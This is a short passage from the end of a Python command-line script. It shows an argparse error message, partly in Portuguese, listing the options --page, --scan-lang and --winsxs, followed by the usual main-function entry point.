    ap.error("use --page, --scan-lang ou --winsxs")


if __name__ == "__main__":
    main()
